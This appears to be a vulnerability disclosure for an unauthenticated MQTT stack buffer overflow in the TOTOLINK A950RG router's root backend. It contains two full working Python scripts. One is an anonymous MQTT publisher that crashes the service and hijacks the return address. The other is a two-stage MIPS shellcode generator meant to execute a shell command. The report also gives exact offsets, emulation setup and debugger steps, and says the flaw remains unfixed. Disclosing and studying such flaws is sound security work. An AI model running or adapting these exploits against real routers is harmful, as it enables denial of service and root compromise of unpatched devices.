# TOTOLINK A950RG

- Vendor: TOTOLINK
- Product: A950RG (AC1200 wireless router)
- Firmware Version: V4.1.2cu.5130_B20200721 (affected range <= V4.1.2cu.5268_B20221104, still unfixed)
- Vulnerability Type: CWE-121 Stack-based Buffer Overflow; combined with CWE-306 Missing Authentication for Critical Function

## Overview

The MQTT backend `bin/cste_sub` in TOTOLINK A950RG firmware runs as **root** and subscribes to `totolink/router/#` on the local broker `cs_broker`. When handling a received topic it copies the **last path segment of the MQTT topic** into a **64-byte stack buffer** with no length check or truncation. The saved `ra` sits only **268 bytes** from the buffer base and the last topic segment is essentially unbounded, so a single `PUBLISH` gives an unauthenticated attacker full control of the return address — and, as verified dynamically, the CPU is then observed **executing data written onto the stack**. The device broker uses the **stock mosquitto configuration** (`etc/mosquitto.conf`, entirely commented out): no `bind_address` (listens on all interfaces), default port **1883**, `allow_anonymous` defaulting to true, no `password_file`, no `acl_file` — so **anyone can connect to 1883 anonymously and publish to any topic with no credentials**:

`python3 -I poc_mqtt.py 127.0.0.1 1883 --len 300`

Note: this attack surface is **MQTT (TCP/1883), not HTTP**; the single message above (last topic segment of 300 'A's) crashes the root backend `cste_sub` (SIGSEGV, `qemu: uncaught target signal 11`). `bin/mon.sh` polls both processes and restarts them when they die, so the DoS can be triggered repeatedly.

## Vulnerability Details

Device startup chain (strings/scripts from `bin/initcste` and `bin/cs_repair.sh`, not inferred):

```
killall cs_broker ;  cs_broker -c /etc/mosquitto.conf &          # broker: 1883, all interfaces, anonymous
killall cste_sub  ;  /bin/cste_sub -h 127.0.0.1 -t totolink/router/# &   # root backend
bin/mon.sh : polls both, restarts them when they die => DoS can be triggered repeatedly
```

`cste_sub` copies the **last topic segment** into a 64-byte stack buffer with no length check:

```
cste_sub:  last segment --> helper 0x402c28 --> copy call 0x402c80 --> dispatcher 0x402cc4
                                             dest buffer P = 0x40800578 (64 B)
                                             saved ra slot = P + 268
```

| Item | Address / offset |
|---|---|
| Destination buffer base `P` | `0x40800578` (64-byte local buffer) |
| Copy input | topic **last segment** (no length check; NUL truncates) |
| **Saved `ra` slot** | **`P + 268`** (overwritten) |
| `sp` at hijacked return | `P + 272` = `0x40800688` |
| Hijack target | `0x40800578` = payload offset 0 |

**Key clarification**: the HTTP surface (`web_cste/cgi-bin/cstecgi.cgi`) cannot reach this sink — the topic is a **hard-coded constant string** (`{"topicurl":"setting/loginAuth",...}` etc.), and only the payload is request-derived. The attack surface is the **MQTT listener itself**. The earlier "loginAuth/password reached unauthenticated via cstecgi.cgi" attribution is withdrawn.

**Key pitfalls**: ① the last segment may not contain `0x00` (truncates), `/` (path separator), `#` or `+` (MQTT wildcards — broker refuses delivery); ② no stack canary/SSP and the stack is executable, which is why PC control works under emulation; ③ on a loaded host MQTT delivery is racy — restart the whole chain (`cs_broker` + `cste_sub`) before each measurement and confirm `cste_sub` is alive, otherwise every later sample is a false negative; ④ `global.so` must stay untouched (md5 `2bef18714506ab6e06e3c8ad70538de7`).

## Proof of Concept

Everything needed is below — the two Python scripts are reproduced in full; no external file is required.

### Environment setup (self-contained)

Firmware TOTOLINK A950RG `V4.1.2cu.5130_B20200721`, MIPS32 little-endian + uClibc 0.9.33, no SSP/canary. User-mode emulation with `qemu-mipsel -cpu 24Kf` is sufficient. Put the extracted `squashfs-root` on the analysis machine and define:

```bash
R=/home/iotsec-zone/fw_work/a950_5130_root/A950RG_V4.1.2cu.5130_B20200721/_TOTOLINK_A950RG_V4.1.2cu.5130_B20200721_ALL.web.extracted/squashfs-root
S=$R/bin/cste_sub
CB=$R/bin/cs_broker

# guard: must match the value seen during validation
md5sum $R/lib/cste_modules/global.so | cut -c1-32
# expected: 2bef18714506ab6e06e3c8ad70538de7

# start the chain (broker + root backend)
for p in 1883; do fuser -k -n tcp $p >/dev/null 2>&1; done
pkill -9 -f cste_sub >/dev/null 2>&1
pkill -9 -f cs_broker >/dev/null 2>&1
sleep 1
setsid env QEMU_LD_PREFIX=$R qemu-mipsel -cpu 24Kf $CB -c $R/etc/mosquitto.conf -p 1883 </dev/null >/dev/null 2>&1 &
sleep 10
setsid env QEMU_LD_PREFIX=$R qemu-mipsel -cpu 24Kf $S -h 127.0.0.1 -t 'totolink/router/#' </dev/null >/tmp/cste_sub.log 2>&1 &
sleep 8
PID=$(pgrep -f 'cste_sub -h' | head -1); echo "cste_sub PID=$PID"
```

Startup-chain evidence (not guessed): `bin/initcste` contains `killall cs_broker 2> /dev/null` + `cs_broker -c /etc/mosquitto.conf &`; `bin/cs_repair.sh:25` contains `/bin/cste_sub -h 127.0.0.1 -t totolink/router/# &`; `bin/mon.sh` polls both and restarts them.

### Script 1 — `poc_mqtt.py` (full source, stdlib only)

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Minimal anonymous MQTT 3.1.1 publisher for the TOTOLINK A950RG `cste_sub` overflow.

No third-party dependency (stdlib `socket` only).  This is the same publisher
used during dynamic validation.  It connects anonymously (no username / password /
client-id auth) to the broker and sends a single PUBLISH whose last topic segment
is the overflow payload.

Usage
-----
    python3 -I poc_mqtt.py HOST PORT --len 300            # DoS: N 'A's
    python3 -I poc_mqtt.py HOST PORT --hex t65.open.hex   # replay a pre-generated topic
    python3 -I poc_mqtt.py --make-ra 0x40800578 --mark MARK -o /tmp/ra.hex  # PC-control payload

Options: --prefix STR --body STR --timeout SEC
Banned bytes in the last segment: 0x00, '/', '#', '+'.
"""
import socket
import struct
import sys
import time

DEFAULT_PREFIX = b"totolink/router/"
DEFAULT_BODY = (b'{"topicurl":"setting/loginAuth",'
                b'"loginAuthUrl":"username=admin&password=admin&flag=1&http_host=127.0.0.1"}')
BANNED = (0x00, 0x2f, 0x23, 0x2b)
P_BUF = 0x40800578      # 64-byte destination buffer base
OFF_RA = 268            # payload offset that lands on the saved return address
OFF_SP = 272            # sp value at the hijacked return (P + 272)
WORD0 = b"\x2e\x2e\x08\x3c"   # lui $t0,0x2e2e -> clean, harmless

def enc_remaining(n):
    """MQTT 'remaining length' variable-byte encoding."""
    out = bytearray()
    while True:
        d = n % 128
        n //= 128
        if n:
            out.append(d | 0x80)
        else:
            out.append(d)
            break
    return bytes(out)

def build_pc_payload(ra, mark=b"MARK", total=320):
    """Payload that overwrites the saved ra with `ra` and executes `mark`."""
    mark = (mark + b"\x00" * 4)[:4]
    pl = bytearray(WORD0 + mark)
    if len(pl) > OFF_RA:
        raise SystemExit("mark too long")
    pl += b"A" * (OFF_RA - len(pl))
    pl += struct.pack("<I", ra)
    if len(pl) < total:
        pl += b"A" * (total - len(pl))
    pl = bytes(pl)
    bad = sorted({hex(b) for b in pl if b in BANNED})
    if bad:
        raise SystemExit("generated payload hits banned bytes: %s" % bad)
    if pl[OFF_RA:OFF_RA + 4] != struct.pack("<I", ra):
        raise SystemExit("internal error: ra slot mismatch")
    return pl

def publish(host, port, topic, body, timeout):
    s = socket.create_connection((host, port), timeout)
    s.settimeout(timeout)
    try:
        var = b"\x00\x04MQTT\x04\x02\x00\x3c" + struct.pack(">H", 5) + b"pub01"
        s.sendall(b"\x10" + enc_remaining(len(var)) + var)
        r = s.recv(4)
        rc = r[3] if len(r) > 3 else -1
        print("  CONNACK=%s rc=%d%s" % (r.hex(), rc, "   (anonymous accepted)" if rc == 0 else ""))
        if rc != 0:
            print("  broker refused connection (rc=%d)" % rc)
            return 2
        vh = struct.pack(">H", len(topic)) + topic + body
        s.sendall(b"\x30" + enc_remaining(len(vh)) + vh)
        seg = topic.split(b"/")[-1]
        print("  published topic=%dB (last segment=%dB)" % (len(topic), len(seg)))
        time.sleep(1.0)
        try:
            s.sendall(b"\xe0\x00")
            time.sleep(0.3)
        except Exception:
            pass
        return 0
    finally:
        try:
            s.close()
        except Exception:
            pass

def main(argv):
    if "--make-ra" in argv:
        i = argv.index("--make-ra")
        ra = int(argv[i + 1], 0)
        mark = b"MARK"
        if "--mark" in argv:
            mark = argv[argv.index("--mark") + 1].encode()
        out = "/tmp/ra.hex"
        if "-o" in argv:
            out = argv[argv.index("-o") + 1]
        prefix = DEFAULT_PREFIX
        if "--prefix" in argv:
            prefix = argv[argv.index("--prefix") + 1].encode()
        pl = build_pc_payload(ra, mark)
        topic = prefix + pl
        with open(out, "w") as f:
            f.write(topic.hex())
        print("wrote %s : %d bytes topic (%d bytes segment)" % (out, len(topic), len(pl)))
        print("  payload[0x00:0x08] = %s   (executes, falls through)" % pl[0:8].hex())
        print("  payload[0x%03x:0x%03x] = %s   <- saved ra = 0x%08x"
              % (OFF_RA, OFF_RA + 4, pl[OFF_RA:OFF_RA + 4].hex(), ra))
        print("  at the hijacked return: sp = 0x%08x" % (P_BUF + OFF_SP))
        return 0
    positional = [a for a in argv[1:] if not a.startswith("-")]
    if len(positional) < 2:
        print(__doc__)
        return 2
    host, port = positional[0], int(positional[1])
    if "--hex" in argv:
        path = argv[argv.index("--hex") + 1]
        with open(path) as f:
            topic = bytes.fromhex(f.read().strip())
    elif "--len" in argv:
        n = int(argv[argv.index("--len") + 1])
        prefix = DEFAULT_PREFIX
        if "--prefix" in argv:
            prefix = argv[argv.index("--prefix") + 1].encode()
        topic = prefix + b"A" * n
    else:
        print(__doc__)
        return 2
    body = DEFAULT_BODY
    if "--body" in argv:
        body = argv[argv.index("--body") + 1].encode()
    timeout = 5.0
    if "--timeout" in argv:
        timeout = float(argv[argv.index("--timeout") + 1])
    bad = sorted({hex(b) for b in topic.split(b"/")[-1] if b in BANNED})
    if bad:
        print("  WARNING: last segment contains banned bytes %s " % bad)
    print("  -> %s:%d" % (host, port))
    try:
        return publish(host, port, topic, body, timeout)
    except OSError as e:
        print("  connect/send failed: %s" % e)
        return 2

if __name__ == "__main__":
    sys.exit(main(sys.argv))
```

### Script 2 — `gen65.py` (two-stage payload generator, full source)

```python
#!/usr/bin/env python3
# gen65.py (host side) - build the A950RG MQTT stack-shellcode payloads.
#   * overflow copies the MQTT topic's LAST segment over a 64-byte frame buffer;
#     payload offset 268 == saved-ra slot, hijacked return jumps to payload_base
#     (0x40800578, stable under qemu-user) = payload offset 0.
#   * execute-from-stack WORKS: plain-gdb run showed SIGILL at 0x4080057c with pc
#     word 0x4b52414d == "MARK" i.e. the CPU fetched and ran our payload bytes.
#   * topic bytes must avoid {00, 2f '/', 23 '#', 2b '+'}. Consequence: every
#     R-type instruction is unusable, as are lw (0x23), sw (0x2b), syscall (0x0c).
#     Usable clean forms: lui / ori / addiu / sb / sh / swl / swr / j / branches.
#   * stage 1 = byte-wise copier that materialises stage 2 into scratch stack then
#     j's there; stage 2 = ordinary MIPS ('open' writes /tmp/c65x, 'exec' runs id>c65i).
import struct, os

BANNED = {0x00, 0x2f, 0x23, 0x2b}
ZERO, AT, V0, V1, A0, A1, A2, A3 = 0, 1, 2, 3, 4, 5, 6, 7
T0, T1, T2, T3, T4, T5, T6, T7 = 8, 9, 10, 11, 12, 13, 14, 15
T8, T9, K0, K1, GP, SP, FP, RA = 24, 25, 26, 27, 28, 29, 30, 31

def r(funct, rs=0, rt=0, rd=0, sa=0):
    return (rs << 21) | (rt << 16) | (rd << 11) | (sa << 6) | funct
def i(op, rs, rt, imm):
    return (op << 26) | (rs << 21) | (rt << 16) | (imm & 0xffff)
def jw(op, tgt):
    return (op << 26) | ((tgt >> 2) & 0x03ffffff)

ADDU    = lambda rd, rs, rt: r(0x21, rs, rt, rd)
MOVE    = lambda rd, rs: ADDU(rd, rs, ZERO)
LUI     = lambda rt, imm: i(0x0f, 0, rt, imm)
ORI     = lambda rt, rs, imm: i(0x0d, rs, rt, imm)
ADDIU   = lambda rt, rs, imm: i(0x09, rs, rt, imm)
LW      = lambda rt, off, rs: i(0x23, rs, rt, off)
SW      = lambda rt, off, rs: i(0x2b, rs, rt, off)
SB      = lambda rt, off, rs: i(0x28, rs, rt, off)
SH      = lambda rt, off, rs: i(0x29, rs, rt, off)
SYSCALL = lambda: r(0x0c)
JR      = lambda rs: r(0x08, rs)
J       = lambda tgt: jw(0x02, tgt)
def BEQ_T1(imm):
    return i(0x04, T1, T1, imm)

PAYLOAD_BASE = 0x40800578
SBUF         = PAYLOAD_BASE - 0x180   # = 0x408003f8, inside the writable region

def banned(w):
    return sorted({hex(b) for b in struct.pack('<I', w & 0xffffffff) if b in BANNED})
def check(w, tag):
    b = banned(w)
    if b:
        raise SystemExit('CONSTRAINT VIOLATION [%s]: 0x%08x bytes %s' % (tag, w & 0xffffffff, b))
    return w
def clean16(v):
    return not any(b in BANNED for b in struct.pack('>H', v & 0xffff))
def clean_addr(a):
    return clean16(a >> 16) and clean16(a)
def words_bytes(ws):
    return b''.join(struct.pack('<I', w & 0xffffffff) for w in ws)
def li(w, rt, val):
    val &= 0xffffffff
    w.append(LUI(rt, (val >> 16) & 0xffff))
    w.append(ORI(rt, rt, val & 0xffff))
    return w

def selftest():
    assert LW(T9, 0, SP) == 0x8FB90000
    assert LW(A0, 4, SP) == 0x8FA40004
    assert r(0x09, 25, 0, 31) == 0x0320F809
    assert ADDIU(SP, SP, -296) == 0x27BDFED8
    assert SW(A0, 4, SP) == 0xAFA40004
    for w in (SB(T1, 0x0102, T2), SH(T1, 0x0102, T2), ADDIU(T1, T0, 0x0101),
              ORI(T2, T2, 0x0505), LUI(T2, 0x4080), J(0x40800404), BEQ_T1(0xffa4),
              ORI(T1, T0, 0x0101)):
        assert not banned(w), (hex(w), banned(w))
    for w in (SW(T0, 0, T3), LW(T0, 0, T3), MOVE(A0, T0), LUI(T1, 0), J(0x40800400),
              BEQ_T1(0x0023), SYSCALL()):
        assert banned(w), (hex(w), banned(w))
    print('# selftest OK: encoder matches firmware words; clean forms verified')

def asm_stage2(mode, buf):
    w = []
    A_SH, A_CC, A_CMD, A_ARGV = buf, buf + 8, buf + 12, buf + 32
    if mode == 'open':
        PATH_S, DATA = b'/tmp/c65x\x00', b'C65_EXEC_OK\n'
        for base, blob in ((buf + 0, PATH_S), (buf + 16, DATA)):
            li(w, T0, base)
            for j in range(0, len(blob), 4):
                chunk = (blob + b'\x00' * 4)[j:j + 4]
                li(w, T1, struct.unpack('<I', chunk)[0])
                w.append(SW(T1, j, T0))
        li(w, A0, buf + 0)
        li(w, A1, 0x0241)
        li(w, A2, 0x01a4)
        li(w, V0, 4005)
        w.append(SYSCALL())
        w.append(MOVE(T3, V0))
        w.append(MOVE(A0, T3))
        li(w, A1, buf + 16)
        li(w, A2, len(DATA))
        li(w, V0, 4004)
        w.append(SYSCALL())
        li(w, V0, 4001); li(w, A0, 0x41)
        w.append(SYSCALL())
    else:
        li(w, T0, A_SH)
        li(w, T1, 0x6e69622f)
        w.append(SW(T1, 0, T0))
        li(w, T1, 0x0068732f)
        w.append(SW(T1, 4, T0))
        li(w, T0, A_CC)
        li(w, T1, 0x0000632d)
        w.append(SW(T1, 0, T0))
        li(w, T0, A_CMD)
        CMD = b'id>/tmp/c65i\x00'
        for k in range(0, len(CMD), 4):
            chunk = (CMD + b'\x00' * 4)[k:k + 4]
            li(w, T1, struct.unpack('<I', chunk)[0])
            w.append(SW(T1, k, T0))
        li(w, T0, A_ARGV)
        li(w, T1, A_SH);  w.append(SW(T1, 0, T0))
        li(w, T1, A_CC);  w.append(SW(T1, 4, T0))
        li(w, T1, A_CMD); w.append(SW(T1, 8, T0))
        w.append(SW(ZERO, 12, T0))
        li(w, A0, A_SH)
        li(w, A1, A_ARGV)
        li(w, A2, 0)
        li(w, V0, 4011)
        w.append(SYSCALL())
        li(w, V0, 4001); li(w, A0, 0x42)
        w.append(SYSCALL())
    return words_bytes(w)

class Unbuildable(Exception):
    pass

def asm_stage1(stage2, scratch):
    w = []
    w.append(check(LUI(T0, 0x2e2e), 'lui t0'))
    w.append(check(ORI(T0, T0, 0x2e2e), 'ori t0'))
    w.append(check(LUI(T9, 0x2e2e), 'lui t9'))
    w.append(check(ORI(T9, T9, 0x3131), 'ori t9'))
    def set_t2(addr):
        if not clean_addr(addr) or addr % 4:
            raise Unbuildable('bad t2 base 0x%08x' % addr)
        w.append(check(LUI(T2, (addr >> 16) & 0xffff), 'lui t2'))
        w.append(check(ORI(T2, T2, addr & 0xffff), 'ori t2'))
    BASES = ((T0, 0x2e), (T9, 0x31))
    def byte_srcs(v):
        out = []
        for reg, low in BASES:
            m = (v - low) & 0xff
            if m == 0:
                continue
            D = (m * 0x0101) & 0xffff
            if clean16(D):
                out.append((reg, D))
        return out
    def pair_srcs(V):
        out = []
        for reg, low in BASES:
            m = (V - (low * 0x0101)) & 0xffff
            if m == 0:
                continue
            if clean16(m):
                out.append((reg, m))
        return out
    n = len(stage2)
    i = 0
    while i < n:
        A = scratch + i
        chosen = None
        for off in range(0x0102, 0x0400, 2):
            if not (clean16(off) and clean16(off + 1)):
                continue
            t2 = A - off
            if t2 % 4 == 0 and clean_addr(t2):
                chosen = (t2, off)
                break
        if chosen is None:
            raise Unbuildable('no store base for byte %d' % i)
        t2, off = chosen
        set_t2(t2)
        while i < n and off <= 0xFEFE and clean16(off) and clean16(off + 1):
            done = False
            if i % 2 == 0 and i + 1 < n and off % 2 == 0:
                V = stage2[i] | (stage2[i + 1] << 8)
                src = pair_srcs(V)
                if src:
                    w.append(check(ADDIU(T1, src[0][0], src[0][1]), 'addiu pair %d' % i))
                    w.append(check(SH(T1, off, T2), 'sh %d' % i))
                    i += 2; off += 2
                    done = True
            if done:
                continue
            src = byte_srcs(stage2[i])
            if not src:
                raise Unbuildable('byte 0x%02x unencodable' % stage2[i])
            w.append(check(ADDIU(T1, src[0][0], src[0][1]), 'addiu b%d' % i))
            w.append(check(SB(T1, off, T2), 'sb %d' % i))
            i += 1; off += 1
    HOLE = 268
    split = HOLE // 4 - 2
    if len(w) <= split:
        raise Unbuildable('program shorter than the ra hole')
    body, rest = w[:split], w[split:]
    pre = body + [check(J(PAYLOAD_BASE + HOLE + 4), 'j over ra hole'),
                  check(ORI(T3, T0, 0x0101), 'jump delay slot'),
                  check(PAYLOAD_BASE, 'ra pointer word')]
    total = len(pre) + len(rest) + 2
    baddr = PAYLOAD_BASE + 4 * (total - 2)
    off = (scratch - (baddr + 4)) // 4
    if -0x8000 <= off <= 0x7fff and clean16(off & 0xffff):
        tail = [check(BEQ_T1(off & 0xffff), 'beq scratch')]
    elif not banned(J(scratch)):
        tail = [check(J(scratch), 'j scratch')]
    else:
        raise Unbuildable('no clean transfer to 0x%08x' % scratch)
    tail.append(check(ORI(T1, T0, 0x0101), 'delay-slot filler'))
    return pre + rest + tail

def find_scratch(need, lo=0x40800100, hi=PAYLOAD_BASE):
    out = []
    for a in range(lo, hi, 4):
        if a + need > PAYLOAD_BASE:
            continue
        if clean_addr(a):
            out.append(a)
    return out

def make(mode):
    tmp2 = asm_stage2(mode, SBUF)
    cands = find_scratch(len(tmp2) + 0x40)
    for a in cands:
        try:
            pl = words_bytes(asm_stage1(tmp2, a))
        except Unbuildable:
            continue
        bad = sorted({hex(b) for b in pl if b in BANNED})
        if bad:
            continue
        print('# mode=%-4s scratch=0x%08x stage1=%3d words payload=%4d B  stage2=%3d B'
              % (mode, a, len(pl) // 4, len(pl), len(tmp2)))
        return pl
    raise SystemExit('no workable scratch address for mode %s' % mode)

if __name__ == '__main__':
    selftest()
    here = os.path.dirname(os.path.abspath(__file__))
    for mode in ('open', 'exec'):
        pl = make(mode)
        topic = b'totolink/router/' + pl
        assert not any(b in BANNED for b in pl), 'payload contains a forbidden byte'
        assert pl[268:272] == struct.pack('<I', PAYLOAD_BASE), 'saved-ra slot wrong'
        assert pl[:4] == struct.pack('<I', LUI(T0, 0x2e2e)), 'entry word wrong'
        open(os.path.join(here, 't65.%s.hex' % mode), 'w').write(topic.hex())
        print('HEX_%s=%s' % (mode.upper(), topic.hex()))
```

### Step 1 — crash the root backend with one message (DoS)

```bash
python3 -I poc_mqtt.py 127.0.0.1 1883 --len 300
for i in $(seq 1 10); do sleep 2; kill -0 $PID 2>/dev/null || { echo "crashed at t=$((i*2))s"; break; }; done
```

Expected: `CONNACK=20020000 rc=0` (anonymous connection accepted), then `qemu: uncaught target signal 11 (Segmentation fault) - core dumped` and `crashed at t≈6s`.

### Step 2 — length sweep (deterministic crash)

```bash
for L in 88 128 200 268 272 300 320; do
  python3 -I poc_mqtt.py 127.0.0.1 1883 --len $L; sleep 3
  kill -0 $PID 2>/dev/null || echo "  len=$L -> CRASH"
done
```

Expected: every length 88–320 crashes; a segment containing `#`/`+` is **not** delivered (wildcards), and `0x00` truncates. Restart the whole chain before each case.

### Step 3 — return-address control (PC control)

```bash
python3 -I poc_mqtt.py --make-ra 0x40800578 --mark MARK -o /tmp/ra.hex
python3 -I poc_mqtt.py 127.0.0.1 1883 --hex /tmp/ra.hex
```

Attach gdb to the backend (`-g 1234`, `target remote :1234`, `continue`). Expected: `Program received signal SIGILL` at `0x4080057c`; `p/x $pc` → `0x4b52414d` (the "MARK" word), `p/x $ra` → `0x40800578`, `p/x $sp` → `0x40800688`. Note the gdb-batch ordering pitfall: `set scheduler-locking on` must come **after** `target remote :1234`, or the whole batch aborts.

### Step 4 — two-stage payload (stage 1 succeeds, stage 2 incomplete)

```bash
python3 -I gen65.py                                   # writes t65.open.hex / t65.exec.hex
python3 -I poc_mqtt.py 127.0.0.1 1883 --hex /tmp/t65.exec.hex
ls -l /tmp/c65x /tmp/c65i                             # expected: No such file
```

Expected: stage 1 runs to completion and materialises stage 2 at `0x408003f8`; stage 2 also begins executing (its strings appear in memory) but crashes **before issuing its syscall**; marker files are **not created** (RCE not achieved).

## Impact

**Dynamically reproduced (reportable)**: unauthenticated remote DoS — one MQTT message crashes the root backend `cste_sub`; `bin/mon.sh` restarts it, so the attacker can trigger it repeatedly for sustained unavailability of all flows depending on that backend (web config delivery, auth messages, status reporting).

**Impact ceiling (exploit not completed; severity context only)**: unauthenticated remote root code execution — no stack canary/SSP, executable stack, controlled return address (CPU observed executing stack data), root backend.

**Scoring**: by reproduced impact **7.5 High** (`CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H`); ceiling 9.8 — this report does **not** claim code execution. Evidence grade **A-**: overflow, offsets, PC control and stack execution are dynamically confirmed; RCE was not completed (blocker localised to the qemu-user emulation layer).

## Reproduction Result

Dynamic verification (qemu-mipsel user-mode, real `cs_broker` and `cste_sub`):

```
$ python3 -I poc_mqtt.py 127.0.0.1 1883 --len 300
CONNACK=20020000 rc=0
published topic=316 B
# then cste_sub crashes:
qemu: uncaught target signal 11 (Segmentation fault) - core dumped
```

PC-control demonstration:

```
Program received signal SIGILL
0x4080057c in ?? ()
(gdb) p/x $pc     ->  0x4b52414d          # the "MARK" word we wrote
(gdb) p/x $ra     ->  0x40800578          # = buffer base = payload offset 0
(gdb) p/x $sp     ->  0x40800688          # = P + 272
```

Two-stage payload: stage 1 runs to completion and materialises stage 2 at `0x408003f8`; stage 2 crashes before issuing its syscall — `ls -l /tmp/c65x /tmp/c65i` → `No such file` (RCE not achieved). Only anomaly: exactly one halfword of the materialised stage 2 (`0x40800134`) carries the previous pair's value, while the host-side interpreter materialises the same payload byte-identically ⇒ difference exists only on the emulated target, a qemu-user fetch artifact; **real-device behaviour was not verified**, so "RCE not achieved" must not be read as "not exploitable on hardware". In the latest firmware `V4.1.2cu.5268_B20221104`, `bin/cste_sub` (md5 `4811a236b1ae25aee1ea568b3eaa6839`) and `etc/mosquitto.conf` (md5 `77ed199364ee06f87f338d4e12729df1`) are byte-identical, and the crash was re-verified dynamically ⇒ the flaw remains unfixed. No real device or online service was contacted.
